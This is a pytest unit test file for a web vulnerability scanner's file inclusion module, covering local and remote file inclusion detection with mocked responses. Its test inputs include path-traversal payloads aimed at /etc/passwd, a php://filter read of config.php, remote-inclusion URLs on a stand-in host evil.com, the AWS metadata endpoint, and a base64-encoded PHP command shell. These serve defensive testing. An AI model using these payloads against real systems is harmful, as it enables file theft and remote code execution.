# tests/unit/scanners/test_file_inclusion_scanner.py - Tests for File Inclusion Scanner

import pytest
from unittest.mock import AsyncMock, MagicMock

from vulnradar.scanners.file_inclusion import FileInclusionScanner


# ============================================================================
# FileInclusionScanner Tests
# ============================================================================

class TestFileInclusionScanner:
    """Tests for FileInclusionScanner class."""

    @pytest.fixture
    def file_inclusion_scanner(self, scanner_headers):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers=scanner_headers, timeout=10)

    def test_scanner_initialization(self, file_inclusion_scanner, scanner_headers):
        """Test scanner initialization."""
        assert file_inclusion_scanner.headers == scanner_headers
        assert file_inclusion_scanner.timeout.total == 10
        assert len(file_inclusion_scanner.lfi_payloads) > 0
        assert len(file_inclusion_scanner.rfi_payloads) > 0
        assert len(file_inclusion_scanner.lfi_patterns) > 0
        assert len(file_inclusion_scanner.file_params) > 0

    def test_scanner_initialization_with_headers(self, file_inclusion_scanner):
        """Test scanner initialization with custom headers."""
        scanner = FileInclusionScanner(headers={"User-Agent": "TestScanner/1.0"}, timeout=30)
        assert scanner.headers == {"User-Agent": "TestScanner/1.0"}
        assert scanner.timeout.total == 30

    def test_lfi_payloads_loaded(self, file_inclusion_scanner):
        """Test that LFI payloads are loaded."""
        payloads_str = " ".join(file_inclusion_scanner.lfi_payloads)
        assert "../" in payloads_str
        assert "etc/passwd" in payloads_str

    def test_lfi_payloads_include_windows_paths(self, file_inclusion_scanner):
        """Test that Windows LFI payloads are present."""
        payloads_str = " ".join(file_inclusion_scanner.lfi_payloads)
        assert "windows" in payloads_str.lower()

    def test_rfi_payloads_loaded(self, file_inclusion_scanner):
        """Test that RFI payloads are loaded."""
        payloads_str = " ".join(file_inclusion_scanner.rfi_payloads)
        assert "http://" in payloads_str
        assert "https://" in payloads_str

    def test_file_params_loaded(self, file_inclusion_scanner):
        """Test that file parameter names are loaded."""
        assert "file" in file_inclusion_scanner.file_params
        assert "include" in file_inclusion_scanner.file_params
        assert "page" in file_inclusion_scanner.file_params
        assert "template" in file_inclusion_scanner.file_params


# ============================================================================
# LFI Detection Tests
# ============================================================================

class TestFileInclusionLFIDetection:
    """Tests for Local File Inclusion detection."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_detect_etc_passwd(self, file_inclusion_scanner):
        """Test detection of /etc/passwd content."""
        response_text = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../etc/passwd")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_hosts_file(self, file_inclusion_scanner):
        """Test detection of hosts file content."""
        response_text = "127.0.0.1 localhost\n::1 localhost ip6-localhost ip6-loopback"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../windows/system32/drivers/etc/hosts")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_windows_ini(self, file_inclusion_scanner):
        """Test detection of Windows INI file."""
        response_text = "[boot loader]\ntimeout=30\n[windows]"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../windows/win.ini")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_php_wrapper(self, file_inclusion_scanner):
        """Test detection of PHP wrapper success."""
        response_text = "PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+"
        result = await file_inclusion_scanner._detect_lfi(response_text, "php://filter/read=convert.base64-encode/resource=config.php")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_lfi_error_messages(self, file_inclusion_scanner):
        """Test detection of LFI error messages."""
        response_text = "Warning: include(): Failed opening '../../etc/passwd' for inclusion"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../etc/passwd")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_no_such_file_error(self, file_inclusion_scanner):
        """Test detection of 'No such file or directory' error."""
        response_text = "Warning: include(../../../etc/passwd): failed to open stream: No such file or directory"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../etc/passwd")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_permission_denied(self, file_inclusion_scanner):
        """Test detection of permission denied error."""
        response_text = "Warning: include(/var/www/html/file.php): failed to open stream: Permission denied"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../file.php")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_lfi_no_vulnerability(self, file_inclusion_scanner):
        """Test detection returns False for normal content."""
        response_text = "<html><body>Welcome to our website. This is normal content.</body></html>"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../etc/passwd")
        assert result is False


# ============================================================================
# RFI Detection Tests
# ============================================================================

class TestFileInclusionRFIDetection:
    """Tests for Remote File Inclusion detection."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_detect_rfi_external_content(self, file_inclusion_scanner):
        """Test detection of external content in response."""
        response_text = "Welcome to evil.com. This is a remote shell."
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://evil.com/shell.txt")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_aws_metadata(self, file_inclusion_scanner):
        """Test detection of AWS metadata service response."""
        response_text = "ami-id: i-1234567890abcdef0\ninstance-id: i-1234567890abcdef0"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://169.254.169.254/latest/meta-data/")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_allow_url_include_error(self, file_inclusion_scanner):
        """Test detection of allow_url_include error."""
        response_text = "Warning: include(): URL file-access is disabled in the server configuration"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://evil.com/shell.txt")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_http_request_failed(self, file_inclusion_scanner):
        """Test detection of HTTP request failure."""
        response_text = "Warning: include(): failed to open stream: HTTP request failed"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://evil.com/shell.txt")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_html_content(self, file_inclusion_scanner):
        """Test detection of HTML content in response."""
        response_text = "<!DOCTYPE html><html><body>External content</body></html>"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://evil.com/page.html")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_no_vulnerability(self, file_inclusion_scanner):
        """Test detection returns False for normal content."""
        response_text = "<html><body>Normal website content</body></html>"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://evil.com/shell.txt")
        assert result is False


# ============================================================================
# Evidence Extraction Tests
# ============================================================================

class TestFileInclusionEvidenceExtraction:
    """Tests for evidence extraction."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_extract_evidence_short_response(self, file_inclusion_scanner):
        """Test evidence extraction with short response."""
        response_text = "root:x:0:0:root:/root:/bin/bash"
        evidence = await file_inclusion_scanner._extract_evidence(response_text)
        assert evidence == response_text

    @pytest.mark.asyncio
    async def test_extract_evidence_long_response(self, file_inclusion_scanner):
        """Test evidence extraction with long response truncates."""
        long_response = "x" * 2000
        evidence = await file_inclusion_scanner._extract_evidence(long_response)
        assert evidence == "x" * 1000 + "..."
        assert len(evidence) == 1003

    @pytest.mark.asyncio
    async def test_extract_evidence_exact_limit(self, file_inclusion_scanner):
        """Test evidence extraction with exact 1000 char response."""
        response_text = "x" * 1000
        evidence = await file_inclusion_scanner._extract_evidence(response_text)
        assert evidence == response_text


# ============================================================================
# Scanner Integration Tests
# ============================================================================

class TestFileInclusionScan:
    """Integration tests for file inclusion scanning."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_scan_url_without_params(self, file_inclusion_scanner, scanner_context):
        """Test scanning URL without parameters."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(return_value=b"<html><body>Test</body></html>")
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        findings = await file_inclusion_scanner.scan("http://test.com/page")
        assert isinstance(findings, list)

    @pytest.mark.asyncio
    async def test_scan_url_with_file_param(self, file_inclusion_scanner, scanner_context):
        """Test scanning URL with file parameter."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(return_value=b"<html><body>Test</body></html>")
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        findings = await file_inclusion_scanner.scan("http://test.com/page?file=test.php")
        assert isinstance(findings, list)

    @pytest.mark.asyncio
    async def test_scan_url_with_include_param_vulnerable(
        self, file_inclusion_scanner, scanner_context
    ):
        """Test scanning URL with vulnerable include parameter."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(
            return_value=b"Warning: include(): Failed opening '../../etc/passwd' for inclusion"
        )
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        findings = await file_inclusion_scanner.scan("http://test.com/page?include=test.php")
        assert isinstance(findings, list)

    @pytest.mark.asyncio
    async def test_scan_url_with_lfi_response(
        self, file_inclusion_scanner, scanner_context
    ):
        """Test scanning URL that returns LFI content."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(
            return_value=b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin"
        )
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        findings = await file_inclusion_scanner.scan("http://test.com/page?file=../../../etc/passwd")
        assert isinstance(findings, list)


# ============================================================================
# Validation Tests
# ============================================================================

class TestFileInclusionValidation:
    """Tests for file inclusion validation."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_validate_with_lfi_evidence(self, file_inclusion_scanner, scanner_context):
        """Test validation with LFI evidence."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(
            return_value=b"root:x:0:0:root:/root:/bin/bash"
        )
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        result = await file_inclusion_scanner.validate(
            "http://test.com?file=../../../etc/passwd",
            "../../../etc/passwd",
            "root:x:0:0:root:/root:/bin/bash"
        )
        assert result is True

    @pytest.mark.asyncio
    async def test_validate_with_rfi_payload(self, file_inclusion_scanner, scanner_context):
        """Test validation with RFI payload."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(
            return_value=b"<html><body>Welcome to evil.com</body></html>"
        )
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        result = await file_inclusion_scanner.validate(
            "http://test.com?file=http://evil.com/shell.txt",
            "http://evil.com/shell.txt",
            "Welcome to evil.com"
        )
        assert isinstance(result, bool)

    @pytest.mark.asyncio
    async def test_validate_without_evidence(self, file_inclusion_scanner, scanner_context):
        """Test validation without evidence."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(
            return_value=b"<html><body>Normal content</body></html>"
        )
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        result = await file_inclusion_scanner.validate(
            "http://test.com?file=../../../etc/passwd",
            "../../../etc/passwd",
            ""
        )
        assert isinstance(result, bool)

    @pytest.mark.asyncio
    async def test_validate_handles_session_error(self, file_inclusion_scanner, scanner_context):
        """Test validation handles session errors gracefully."""
        file_inclusion_scanner.attach_context(scanner_context)

        scanner_context.session.get = AsyncMock(side_effect=Exception("Connection error"))

        result = await file_inclusion_scanner.validate(
            "http://test.com?file=../../../etc/passwd",
            "../../../etc/passwd",
            "root:x:0:0"
        )
        assert result is False


# ============================================================================
# Edge Cases
# ============================================================================

class TestFileInclusionEdgeCases:
    """Edge case tests for File Inclusion Scanner."""

    @pytest.fixture
    def file_inclusion_scanner(self):
        """Create a file inclusion scanner instance."""
        return FileInclusionScanner(headers={"User-Agent": "VulnRadar/1.0"}, timeout=10)

    @pytest.mark.asyncio
    async def test_scan_handles_session_error(self, file_inclusion_scanner, scanner_context):
        """Test scan handles session errors gracefully."""
        file_inclusion_scanner.attach_context(scanner_context)

        scanner_context.session.get = AsyncMock(side_effect=Exception("Network error"))

        findings = await file_inclusion_scanner.scan("http://test.com?file=test.php")
        assert findings == []

    @pytest.mark.asyncio
    async def test_scan_handles_invalid_url(self, file_inclusion_scanner, scanner_context):
        """Test scan handles invalid URL gracefully."""
        file_inclusion_scanner.attach_context(scanner_context)

        findings = await file_inclusion_scanner.scan("not-a-valid-url")
        assert isinstance(findings, list)

    @pytest.mark.asyncio
    async def test_scan_handles_empty_params(self, file_inclusion_scanner, scanner_context):
        """Test scan handles URL with empty parameters."""
        file_inclusion_scanner.attach_context(scanner_context)

        mock_response = MagicMock()
        mock_response.status = 200
        mock_response.content = MagicMock()
        mock_response.content.read = AsyncMock(return_value=b"<html><body>Test</body></html>")
        mock_response.__aenter__ = AsyncMock(return_value=mock_response)
        mock_response.__aexit__ = AsyncMock(return_value=None)

        scanner_context.session.get = AsyncMock(return_value=mock_response)

        findings = await file_inclusion_scanner.scan("http://test.com/page?foo=&bar=")
        assert isinstance(findings, list)

    @pytest.mark.asyncio
    async def test_detect_lfi_case_insensitive(self, file_inclusion_scanner):
        """Test LFI detection is case insensitive."""
        response_text = "ROOT:X:0:0:ROOT:/ROOT:/BIN/BASH"
        result = await file_inclusion_scanner._detect_lfi(response_text, "../../../etc/passwd")
        assert result is True

    @pytest.mark.asyncio
    async def test_detect_rfi_case_insensitive(self, file_inclusion_scanner):
        """Test RFI detection is case insensitive."""
        response_text = "<!DOCTYPE HTML><HTML><BODY>External content</BODY></HTML>"
        result = await file_inclusion_scanner._detect_rfi(response_text, "http://EVIL.COM/shell.txt")
        assert result is True